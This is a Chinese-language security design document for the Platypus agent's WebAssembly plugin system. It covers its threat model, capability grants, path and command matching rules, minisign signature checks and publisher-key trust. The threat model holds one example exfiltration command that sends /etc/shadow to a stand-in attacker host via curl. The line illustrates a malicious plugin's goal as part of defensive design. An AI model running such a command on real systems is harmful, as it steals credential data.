# 插件的安全模型

本文说明 Platypus 插件系统每一层的安全思路，以及在代码里由什么来保证。请先读 [AUTHORS.md](../../plugins/AUTHORS.md)（开发，英文）和
[USERS.md](USERS.md)（使用）；这里是从安全架构的角度来看。

## 威胁模型

这个系统防范三类攻击者：

1. **恶意的插件作者。** 他发布一个插件，声称只需要无害的权限（“只是监视磁盘！”），暗地里却想运行
   `exec /bin/curl http://evil.example/$(cat /etc/shadow)`。防范方法：权限必须声明，并由管理员确认后授予；
   插件在 WebAssembly 沙箱里运行，没有系统调用。

2. **传输途中或存储中的篡改。** .wasm 或 `plugin.yaml` 在作者签名的机器和 agent 的 wasm 运行时之间被修改：
   镜像站被攻破，从插件市场下载时遇到中间人，或者在 agent 主机上被改动。防范方法：minisign 的 Ed25519 分离签名，
   在安装时**和每次加载时**（extism 实例冷启动）都会验证。

3. **攻破之后的横向移动。** 攻击者控制了一个插件，想以此攻击主机、agent 自己的数据或其他插件的数据。
   防范方法：线性内存互相隔离（每个插件有自己的 wazero 运行时）；每个插件有单独的数据目录，权限为 0700；
   每个插件有自己的权限清单，一个插件被攻破，不会让另一个能做的事变多。

这个系统**不能**防范：

- agent 所在的主机被攻破（拿到主机的 root，就能绕过所有用户态的沙箱）。
- 系统签名密钥泄露（信任这个密钥的 agent 都会自动安装伪造的“系统”插件；要更换密钥，需要重新构建 agent）。
- 共用一个 CPU 的插件之间，通过时间差泄露信息的侧信道。

## 沙箱：WebAssembly 和 wazero

每个插件实例都是一个全新的 wazero 运行时：

- **只有线性内存。** 没有系统调用，也不能通过 FFI 调用 agent 的 Go 代码，只能使用我们明确注册的主机函数。
- **每次调用都有时限**，用 `context.WithTimeout` 实现，时长来自 `manifest.resources.max_invocation_ms`。
  wazero 的 `WithCloseOnContextDone(true)` 保证到了时限，停下的是运行时本身，而不只是调用它的 goroutine。
  流会一直持续到对端结束；对流来说，时限只计算从上次传输数据到现在的时间，不包括等待读写的时间。
- **内存上限**，用 `wazero.RuntimeConfig.WithMemoryLimitPages` 设置，数值来自 `manifest.resources.max_memory_mb`。
  要求超过 1 GiB 的插件，在检查清单时就会被拒绝。这个上限针对每个 wasm 实例；agent 为每个插件最多保留 4 个实例，
  有流的插件最多 16 个（可以用 `resources.max_instances` 调低，或调高到最多 16），并且按插件的 `max_memory_mb` 计算，总数不超过 512 MiB 能容纳的数量。
  所以一个插件的线性内存始终不超过 max(`max_memory_mb`, 512 MiB)。调用发生 trap、超时或失败的实例会被丢弃；
  5 分钟没有人使用的插件会被卸下。
- **没有默认的 WASI 挂载。** EnableWasi=true 让插件能使用 extism 的 WASI 标准库（printf、malloc），
  但 `AllowedPaths` / `AllowedHosts` 特意留空：所有 IO 都必须经过我们的主机函数。

## 权限模型

权限（capability）是一组固定的、数量不多的项目，定义在 `internal/pluginbundle/manifest.go`：

```
log         kv          sysinfo     exec        commands    fs.read
fs.write    net.http    process     net.dial    net.listen
```

有了 `fs.write`、`process`、`net.dial` 和 `net.listen`，插件可以修改文件、运行接在终端上的命令、主动连接其他地址、接受别人的连接。
`net.http` 可以声明，也可以授予，但还不能用：所有请求都会被拒绝。

插件**不能自己发明新的权限**。要增加一项，必须发布新的 agent，里面有对应的主机函数和检查代码。

一项权限要经过三步：

1. **声明。** 清单列出插件需要的每项权限和它的参数（`exec.commands`、`fs.read.paths`、`fs.write.paths`、
   `process.commands`、`net.dial.targets`、`net.listen.binds`、`net.http.hosts`）。
2. **授予。** 安装时，管理员确认其中的一部分（在网页界面的对话框里，或用 REST 接口的 `granted_capabilities`）。
   真正**起作用**的是授予的这一部分，清单里请求的只是上限。
3. **检查。** 每个主机函数在每次调用时都检查已授予的权限，不在其中就返回 `capability_denied`。在其中的，还要符合这项权限的参数：
   如果允许的路径里有 `/etc/nginx`，就可以读取它；而 `/etc/shadow`，即使授予了 `fs.read` 也不能读取，
   除非清单的 `fs.read.paths` 列出了它，**并且**管理员确认过。

三层防护，逐层收紧：

```
operator confirmation ⊂ manifest declaration ⊂ allCapabilities
```

如果插件更新后声明的权限超出了管理员以前授予的，就需要重新确认：原来授予的保留，新增的由你选择要不要授予。

## 允许的路径怎样匹配（`fs.read`）

`capabilities.fs.read.paths` 是一组绝对路径。读取路径 P 时，要满足这些条件才允许：

- 先执行 `filepath.Clean(P)`，并**立即用 `filepath.EvalSymlinks` 解析**，解析后的路径等于某个允许的条目，或在它下面
  （条目本身也会解析符号链接）。
- 按**路径的各级名称**比较：`/etc/nginx2` 不在 `/etc/nginx` 下面。
- 插件传入符号链接的路径，或传入解析后的路径，都可以，检查是一样的。
- 带有 `*`、`**` 或 `?` 的条目是通配符，与解析后的路径匹配：`*` 和 `?` 只在一级名称之内，`**` 可以跨越多级。
  `/**/.bash_history` 允许所有叫这个名字的文件，不允许其他文件（命令历史的采集插件为每种历史文件名写一个这样的条目）。
  `/hom?` 是 `/home` 目录本身，不包括它下面的内容（SSH 审计的采集插件这样读取各个主目录的权限，进入主目录后只能访问
  `/**/.ssh/**`）。`/var/log/wtmp.*` 允许日志旁边轮转出来的文件，而不用允许整个目录（登录的采集插件）。
  `/**/.bashrc` 这一类条目，让自启动的采集插件能读取每个主目录里的启动文件，不管主目录在哪里，但不能读取旁边的其他文件。
  `/proc/*/comm` 让容器的采集插件得到进程的名称，以便知道 Docker 是否在运行，但得不到命令行和环境变量。
  凭据文件的采集插件按名称列出它要找的文件（`/**/.aws/credentials`），以及通向这些文件的每一级目录。
  `/proc/*/fd/*` 让网络安全的采集插件知道每个套接字属于哪个进程。那里的其他链接指向的内容不会被打开，
  因为解析后的路径不在允许的范围里。

没有哪项权限只包含文件的所有者和模式：`fs.read` 既允许 `host_fs_stat`，也允许读取内容。凭据文件的采集插件只使用前者，
但这只是它的代码做到的，由它的测试检查，agent 并不强制。

最容易忽略的是符号链接。假设清单里有 `fs.read.paths: [/etc/nginx]`，管理员又创建了符号链接
`/etc/nginx/leak -> /etc/shadow`，插件**也不能**访问 /etc/shadow：解析后的路径不在允许的范围里，会被拒绝。
`host_fs_test.go` 里有这项测试。

在 Linux、macOS 和 BSD 上，如果链接既不属于 root，也不属于运行 Agent 的用户，那么它只能指向链接所有者自己的文件，
或者所有人都可以读取的文件：

- “所有人都可以读取”是指文件有 `o+r`，并且路径上的每个目录都有 `o+x`。要列出目录，目录本身需要同时有这两项。
- 如果文件有多个名字（硬链接），并且所在目录属于这样的用户，或者其他用户可以写入该目录，规则相同。
- 否则错误是 `capability_denied: link_to_file_of_another_user`。因此，所有者只能通过用户组读取的文件，不会跟随链接去读取。
- 如果插件的 `fs.read.paths` 里有 `/`（例如文件管理器的插件），它本来就可以读取所有文件，所以不受这条和下一条规则限制。

如果文件位于这样的用户的目录下面，那么只有文件也属于这个用户，或者所有人都可以读取它时，才会读取：谁拥有目录，谁就能决定里面的名字。

- 不论有多少层目录都是这样，所以主目录里属于 root 的目录也一样。如果文件在两个用户的目录下面，只有所有人都可以读取时才会读取。
- 多个用户都能放入文件的目录不属于任何用户，所以下面的文件只有所有人都可以读取时才会读取。这样的目录有两种：所有人都可以写入的目录，
  以及属于 root、某个组可以写入而且没有粘滞位的目录。在 `/tmp` 里，到了属于 root 的目录就不再受限，因为别人不能移动它。
  `/var/log` 是例外，因为 Ubuntu 让日志服务的组可以写入它。
- 否则错误是 `not read: belongs to another user`。采集插件会记下这一点，然后继续。
- `host_fs_stat` 和列出目录不受影响：仍然可以知道所有者、权限和大小。
- `/proc` 和 `/sys` 除外，因为用户不能在那里起名字。

打开、列出或修改的文件，就是检查过的那一个：访问路径时逐个目录前进，并直接使用已经打开的目录（`host_fs_at.go`）。
无法解析的路径会报告为不存在，不会打开；`host_fs_stat` 和 `host_fs_readlink` 仍然可以返回这种链接本身的信息。
FIFO、套接字和设备会被拒绝，错误是 `not_regular_file`。

## 允许的命令怎样匹配（`exec`）

`capabilities.exec.commands`（以及规则相同的 `capabilities.process.commands`）列出插件可以运行什么。条目是绝对路径：

- 普通路径只允许这一个路径，它可以是链接：插件要求运行 `/usr/sbin/nginx`，运行的就是主机上这个位置的程序。
  如果管理员想让插件运行 `/usr/local/sbin/nginx`，必须另外加一条。不会按前缀或文件名匹配。请优先使用这种写法。
- 带有 `*`、`**` 或 `?` 的条目是通配符（`*` 和 `?` 只在一级名称之内，`**` 可以跨越目录）。
  要求运行的命令必须是绝对路径，不能有 `.`、`..` 或重复的分隔符。然后解析链接，链接最终指向的程序也必须在允许的范围里，
  实际运行的就是那个程序。所以 `/opt/tool/**` 不包括 `/opt/tool/sh -> /bin/sh`，这样的命令请用它自己的路径单独列出。
- 单独的 `*` 允许所有命令，包括从 `PATH` 里查找的命令名。它是给自带的终端插件（`sys-process`）用的。

只有管理员才能写入的目录，才可以使用通配符。

除非列出了 `*`，否则插件传给命令的环境变量，不能改变会运行哪些程序或库的代码：动态链接器的变量
（`LD_*`、`DYLD_*`、`GCONV_PATH`、`GLIBC_TUNABLES`）和 shell 启动用的变量（`BASH_ENV`、`ENV`、导出的函数）会被拒绝，
`PATH` 里也只能有系统自己的目录。解释器能运行任意代码，所以只能授予你完全信任的插件。

命令的超时也适用于它留下的子进程：命令退出或被结束后五秒，就不再读取子进程的输出。

参数会原样传给命令，agent 不检查它们：允许运行 `/usr/bin/awk` 的插件可以运行任何 awk 脚本，也就等于能执行任意代码。
正因为这样，exec 才是一项需要专门授予的权限。

`/usr/bin/docker`、`podman` 和 `crictl` 也是一样，容器的采集插件可以运行它们。这个插件只读取信息；如果 Docker 没有运行，
它也不去连接，因为连接可能会把 Docker 启动起来。但这项权限本身允许它启动特权容器，而 agent 以 root 运行，或属于 `docker` 组时，
特权容器就等于主机的 root。

硬件的采集插件（`sys-hardware-linux`）可以运行 `smartctl`。它实际只会运行 `smartctl --json=c -H -A -i -n standby DEVICE`，
设备来自它自己列出的主机磁盘。但**权限针对的是程序，不是参数**：`smartctl -s off` 会关闭磁盘的 SMART，
另一些参数会启动检测或修改磁盘的设置。

[Web 服务器](WEB_SERVERS.md)插件读取可能含有密码的 `/etc/nginx` 和 `/etc/caddy`，只返回其中的名称、地址和路径。
它和[数据库](DATABASES.md)插件都不使用 `exec`，它们要求的是固定命令。

## 固定命令（`commands`）

`capabilities.commands` 列出完整的命令行，以及用户和时间限制。插件只能说出命令的名称，不能修改或添加任何内容。
安装之前，每条命令显示为一行；升级时如果改动了某一条，需要重新批准。它不包括 `exec`，只适用于 Linux agent（[设计](../../design/fixed-commands.md)）。

- 程序，以及通往它的每个目录和链接，都必须属于 root，并且其他人不能写入。agent 启动的就是它检查过的文件。
  set-user-id 程序会被拒绝；对于脚本，还会检查它的解释器。
- 命令没有终端，没有输入，环境变量只有 `PATH`、`LC_ALL=C` 和 `HOME=/dev/null`。
- 要以另一个用户运行，agent 必须以 root 运行。

仍然要阅读这些命令：带有有害脚本的 `sh -c` 也是固定命令，而且插件能看到全部输出。

登录的采集插件（`sys-logins-linux`，必装的系统插件）可以运行 `/usr/bin/journalctl` 和 `/bin/journalctl`。
agent 以 root 运行时，它们能读取整个系统日志，而不只是插件要查询的 sshd、sudo 和 su 的条目。
它返回的内容里可能有别人误当作用户名输入的密码：这样的条目标有 `user_known: false`。除了服务端，
其他使用 `collect_auth_events` 的程序要自己隐藏它们（[可能是密码的名称](../inventory/access.md#可能是密码的用户名)）。

## 验证签名

我们使用 **minisign** 的 Ed25519 签名（与 [minisign(1)](https://jedisct1.github.io/minisign/) 使用的算法相同）。
每个作者有一个发布者密钥；.minisig 文件是分离的签名，和 .wasm 放在一起。

一个签名同时保护 **wasm 和 `plugin.yaml`**。签名是对 wasm 做的；而可信注释（trusted comment，minisign 会把它一起签名）里有
`plugin.yaml` 的 sha256（[设计](../../design/signed-manifest.md)，#568）：

```
trusted comment: platypus-plugin:1 com.example.disk@1.2.0 manifest-sha256:<64 hex digits>
```

所以 ID、版本和权限都由发布者确定：`plugin.yaml` 的任何改动，哪怕只是一个空格，都要重新签名。
CLI、服务端、agent 和网站的检查使用同一个函数，即 `internal/pluginbundle/package.go` 里的 `VerifyPackage`。

整个过程中验证三次：

1. **在服务端**，发给 agent 之前。系统插件在启动时检查一次，没有通过的不使用，并写入日志。
2. **安装时在 agent 上**，解压和加载之前。防范文件从管理员手中到磁盘之间，在服务端、传输途中或上传时被篡改。
3. **每次加载时**，包括 agent 重启后。防范安装以后，有人在主机的文件系统里改动它。

安装时验证失败：agent 返回 `signature_mismatch` 或 `manifest_changed`，磁盘上不留下任何东西。重新加载时验证失败：
不加载这个插件，agent 在日志里写明原因，文件留在原处。

**用旧方式签名的插件。** 在 v2.0.0-rc.1 及之前，签名只保护 wasm。CLI、服务端和 agent 都拒绝安装这样的插件（`manifest_not_signed`），
要由作者重新签名。已经安装的继续运行；agent 启动时会在日志里列出它们一次（`plugin.load.manifest_not_signed`）。
v2.0.0-rc.1 的 agent 能运行用新方式签名的插件，但不会核对清单，这一步由服务端替它们做。

## 固定发布者的公钥

安装请求里，签名的 wasm 旁边带有发布者的公钥。所以仅凭签名，只能证明这个插件就是服务端认可的那一个。
agent 按 key id 固定公钥：

- **系统发布者的公钥。** 编译在 agent 里（`internal/pluginbundle/system_publisher.go` 里的 `SystemPublisherKey`，
  与服务端的 `internal/server/sysplugins/embedded/system-plugins/publisher.pub` 是同一个，由测试保证一致）。
  如果安装时用它的 key id 带来另一个公钥，会被拒绝；加载时，这个 key id 始终对应编译在内的公钥，不管 `publishers/` 里有什么。
- **其他 key id：第一次使用即信任。** 某个 key id 第一次用来安装插件时，公钥保存在 `publishers/<key_id>.pub`。
  以后的安装用同一个 ID 带来不同的公钥时，会被拒绝，错误是 `publisher_key_conflict`（写入 agent 日志，
  并作为安装失败的原因报告给服务端）。已保存的公钥绝不会被覆盖，所以已安装的插件始终使用当初验证它的公钥。

固定公钥并不能阻止服务端带来 agent 从未见过的 key id：哪些密钥可以为服务端安装的插件签名，由服务端决定（见下文）。

## 插件索引

索引里有发布者的公钥，所以能修改索引的人，就能让服务端信任一个密钥。因此，官方索引用系统密钥签名
（[设计说明](../../design/plugin-directory.md)，英文）。服务端只在下面两条都符合时才接受它：

- 签名 `index.json.minisig` 覆盖整个文件，并写有 `platypus-index:1`，所以插件的签名不能用在这里；
- 签名的时间不早于这台服务端从这个地址接受的上一份索引。

安装之前，服务端还会把插件的 wasm 和 `plugin.yaml` 与索引里的 sha256 核对。

你自己的索引可以不签名，除非同一个地址以前的索引有签名。不签名时，能修改这个文件的人就能加入密钥。

## 服务端信任哪些发布者

服务端有一份全局的插件发布者密钥名单（`plugin_publishers`，用 `admin:settings` 管理；#475）。它发出的每次安装
（一个 agent、多个 agent、来自插件市场、来自文件，或系统插件），在到达 agent 之前都要检查密钥：

1. 清单的 `signature.key_id` 必须是随附公钥的 ID（两种写法都可以，见 `KeyIDMatches`），否则返回 400。
2. `com.platypus.` 开头的 ID 保留给 Platypus 自带的插件。这样的插件必须使用系统发布者的密钥，或服务端自己的
   [替换插件](#系统插件的信任)所用的密钥；其他密钥不管是否受信任，都返回 400。索引里这样的条目会被忽略。
3. 如果服务端已经知道这个 key id，但公钥不同（或者它冒用系统密钥的 ID），返回 409 `publisher_key_conflict`。
   所以不用等到了 agent 才发现冲突。
4. 第一次见到的密钥会记录下来，状态为不信任，并记下是谁发来的（`first_seen_by`，`user:<id>`）。
   agent 上已在运行的插件，它们的密钥也这样记录，但只有 ID（`agent:<id>`），时间是服务端列出或核对 agent 的插件时。
   记录下来不表示信任，也不会停止那些插件。
5. 密钥必须受信任，除非打开了设置项 `plugins.allow_unknown_publishers`；否则返回 409 `publisher_not_trusted`
   （响应体：`error`、`code`、`plugin_id`、`version`、`key_id`）。批量安装会整个被拒绝一次，没有 agent 会收到插件。

符合下面任意一条的密钥是受信任的：

- **编译在服务端里的系统发布者密钥**（自动信任，不保存；用它签名的安装跳过这项检查）；
- **插件市场的索引**为要安装的这个插件版本**列出的密钥**，除非管理员取消了对它的信任。这种信任也是自动的，不保存：
  使用哪个索引由管理员选择。
  只有当前使用的索引才算：不使用索引，或换用另一个之后，服务端会忘掉之前那个列出的密钥；
- **管理员信任的密钥**（`PUT /api/v1/plugins/publishers/:key_id`，活动日志里是 `plugin.publisher.trust`；
  `DELETE` 取消信任，即 `plugin.publisher.untrust`）。

每次安装的活动记录里都有 `publisher_key_id` 和 `publisher_status`（`system`、`trusted`、`marketplace` 或 `unknown`）。
网页界面在每个插件旁边和安装对话框里，都用标记显示同样的状态，所以管理员在安装前就能看到发布者是未知的；
MCP 客户端可以读取它（`list_plugins`），但不能修改信任。

**默认值。** 全新的部署拒绝未知发布者（`plugins.allow_unknown_publishers` 为 false）。如果增加这份名单的迁移（000068）执行时，
部署里已经有项目或主机，这项设置就会设为 true，让以前可行的安装继续可行；管理员把用到的密钥都设为信任以后，再关闭它。
重置这项设置会回到默认值 false。

**信任密钥意味着什么。** 信任针对的是插件由谁制作，而不是它的 `plugin.yaml` 要求什么：权限仍然由管理员在安装时确认。
agent 自己固定公钥时（见上文），对新的 key id 仍是第一次使用即信任；阻止未知密钥到达 agent 的，是服务端的这份名单。

## 升级时权限范围的变化

管理员确认的是所安装的那个版本的权限，不包括以后的版本。所以，每次覆盖已安装的插件时（升级、回滚，或用任何接口安装同一个 ID），
服务端都会实时向 agent 查询，与它现在运行的版本比较（#475）：

- 升级后，主机已授予的权限，只要新版本仍然请求，就会保留；新请求的类别不会授予，除非请求里写明要授予。
- 这些情况算作**扩大**：第一次授予某个类别；已授予的类别涉及新的路径、命令或主机；签名的密钥与已安装的插件不同；
  或者 agent 没有报告已安装插件声明的范围（#475 之前构建的 agent，这时变化未知，按扩大处理）。
- 如果插件不是由系统密钥签名的，扩大时会返回 409 `scope_change_needs_approval`（带有变化的内容），直到请求里设置了
  `confirm_scope_change`。批准可以只针对看过的那种变化：`scope_digest` 是版本、密钥、授予的类别和新增项的哈希值，
  安装时算出的变化必须与它一致。批量升级和批量安装必须带有 digest，所以为一台主机做的批准，不会扩大另一台变化不同的主机的权限；
  那些主机返回 `needs_approval`，什么也不会收到。
- 每次升级都先进行上面的发布者检查。
- **每台主机都有的系统插件是例外**：服务端核对插件时直接升级它们，不需要批准（管理员信任这个构建，也就信任了它们）。
  如果这样的升级扩大了系统插件的权限范围，服务端会在日志里写入警告，并记录一条活动 `plugin.system.scope_widened`
  （操作者为 `system:reconcile`），内容是变化。
- [由管理员选择安装的系统插件](USERS.md#服务端自带的插件)不是例外。只有新版本声明的权限不比原来多时，服务端核对时才会升级它，
  并保留原来授予的权限。v2.0.0 之前的 agent 不会说明已安装的版本声明了什么，它会得到新版本，权限仍是原来授予的那些。其他情况都要像上面那样等待批准。

网页界面从不自己发送 `confirm_scope_change`：升级、安装和批量操作的对话框会显示服务端给出的变化，
等管理员勾选下面的复选框以后，才发送批准和那种变化的 digest。批量操作的对话框对每个 digest 询问一次，适用于 digest 相同的主机。
MCP 没有安装或升级的工具。

覆盖已安装的插件时，活动记录里带有 `from_version`、`scope_widens`、`scope_digest`；如果权限范围扩大，还有 `scope_approval`
（`confirmed`、`system`，被拒绝的是 `missing`）。

## 系统插件的信任

系统插件（`internal/server/sysplugins/embedded/system-plugins/` 下的文件）都由一个**系统签名密钥**签名。
它的公钥在服务端程序里（`publisher.pub`，每次安装系统插件时一起发送），也在 agent 程序里（见上文的固定公钥）。
私钥不在代码仓库里；只有 Platypus 的维护者能制作新的系统插件。

系统插件：

- 每次 agent 连接时，由服务端核对并下发；如果 agent 上有同一 ID、但由其他密钥签名的插件，也会被替换。
- 授予**它们声明的所有权限**，不询问管理员（管理员信任这个构建，也就信任了它们）。
- 不能通过 REST 卸载（`ErrPluginIsSystem`）；即使卸载了，下次连接时也会重新安装。

管理员可以在 `<data-dir>/system-plugins/` 下放一套自己的文件来替换它们（里面有 `publisher.pub` 就会使用）。
用内置密钥签名的，直接使用。用其他发布者密钥签名的，服务端会拒绝启动，除非带有 `--system-plugins-custom-key`
（`PLATYPUS_SYSTEM_PLUGINS_CUSTOM_KEY`）。所以，有人把一个密钥悄悄放进数据卷，也不会让它成为信任的根。
核对时照常下发这套插件；但从中手动安装（`install_system`），要像其他密钥一样通过服务端的发布者检查：
由服务端管理员信任这个自定义密钥，否则安装会被拒绝。自定义密钥必须使用自己的 key id，用内置密钥的 ID 会被 agent 拒绝。

更换系统签名密钥需要各部分一起进行：用 `task plugins:stage -- --new-key` 生成新密钥（不带这个参数时，如果找不到密钥就会停止）；
用新密钥替换 `publisher.pub` 和 `SystemPublisherKey`；用新密钥重新签名每个系统插件；重新构建并部署服务端和 agent。
仍在运行旧构建的 agent，会以第一次使用即信任的方式，信任新密钥和它的新 key id。

## 资源记录

每次 Invoke 都会写入 agent 的结构化日志：

- `plugin_id`、`method`、`correlation_id`
- `granted_capabilities`（这次调用实际拥有的权限）
- `elapsed_ms`
- `error`（成功时为空，否则是 `capability_denied: …` 等）

服务端的活动日志里也有安装、卸载和启用的记录。两者合在一起，可以查到：哪个管理员安装了由哪个密钥签名的哪个插件，
插件得到了哪些权限，每次什么时候被调用，用了多久。

## 攻击者需要做到什么

要让恶意插件在 agent 上运行，攻击者必须做到下面其中一件事：

1. **拿到 agent 已经信任的发布者密钥**，用它签名并安装伪造的插件。应对办法：更换发布者密钥
   （管理员从 `publishers/` 删除旧的 `.pub`，分发新的）。伪造的插件会一直运行到下次重启；吊销是 Phase 2 的功能。

2. **拿到 agent 所在主机的 root**。这样就绕过了一切，插件沙箱不再起作用。

3. **说服管理员安装插件、授予 `exec`，并在允许的命令里加上他想要的命令**。这就是社会工程，沙箱这样的技术手段解决不了。
   我们能做的，是在安装对话框里把权限显示得足够醒目，让管理员注意到没有理由的 `exec` 请求。

这个系统不能防范：

- 作者发布一个恶意插件，但不要求额外的权限。它在 32 MB 的沙箱里运行，没有 IO，最坏的情况是它导出的方法返回错误的数据。
  这只能靠作者的信誉来判断，技术上发现不了。

## 审查清单

在生产环境的 agent 上，给第三方插件授予权限之前：

- [ ] 已通过其他渠道核实发布者密钥（来自谁？什么时候签的名？）。
- [ ] 已阅读清单的 `capabilities` 部分。如果插件是恶意的，这些权限会造成危害吗？
- [ ] 已查看清单的 `homepage` 和作者。可信吗？
- [ ] 已确认 .wasm 的 sha256 与发布者公布的一致（来自插件市场的，索引仓库里有记录）。
- [ ] 只授予了插件工作所需的**最少**权限。以后确有需要时再增加。
- [ ] 已为 `error` 字段不为空的 `plugin.invoke` 日志设置告警：插件如果经常得到 `capability_denied`，
      要么是配置有误，要么是在尝试不该做的事。

## 相关文档

- [AUTHORS.md](../../plugins/AUTHORS.md)：构建插件（英文）
- [USERS.md](USERS.md)：安装和管理插件
- `internal/agent/plugin/host_*.go`：实际进行检查的代码
